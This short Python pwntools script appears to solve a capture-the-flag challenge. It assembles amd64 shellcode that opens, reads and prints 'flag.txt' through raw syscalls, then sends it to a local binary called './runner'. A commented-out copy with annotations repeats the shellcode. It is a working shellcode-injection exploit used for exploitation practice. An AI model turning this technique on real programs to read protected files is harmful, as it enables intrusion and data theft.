from pwn import *

p = process("./runner")
context.arch = "amd64"

thing = u64(b"flag.txt")

payload = asm(f"""
							push 0

							mov rax, {thing}
							push rax

							mov rax, 2
							mov rdi, rsp
							mov rsi, 0
							mov rdx, 0
							syscall

							mov r10, rax
							mov rax, 0
							mov rdi, r10
							sub rsp, 20
							mov rsi, rsp
							mov rdx, 20
							syscall
							
							mov rdx, rax
							mov rax, 1
							mov rdi, 1
							mov rsi, rsp	
							syscall		

							mov rax, 3
							mov rdi, r10
							syscall

							mov rdi, 0
							mov rax, 0x3c
							syscall
""")

# payload = asm("""
# 							push 0

# 							# push flag name into stack
# 							mov rax, {thing}
# 							push rax

# 							# open()
# 							mov rax, 2
# 							mov rdi, rsp
# 							mov rsi, 0
# 							mov rdx, 0
# 							syscall

# 							# read()
# 							mov r10, rax
# 							mov rax, 0
# 							mov rdi, r10
# 							sub rsp, 20
# 							mov rsi, rsp
# 							mov rdx, 20
# 							syscall
							
# 							# write()
# 							mov rdx, rax
# 							mov rax, 1
# 							mov rdi, 1
# 							mov rsi, rsp	
# 							syscall		

# 							# close()
# 							mov rax, 3
# 							move rdi, r10
# 							syscall

# 							# exit()
# 							mov rdi, 0
# 							mov rax, 0x3c
# 							syscall
# """)

print(payload)

p.sendlineafter(b"that\n", payload)

p.interactive()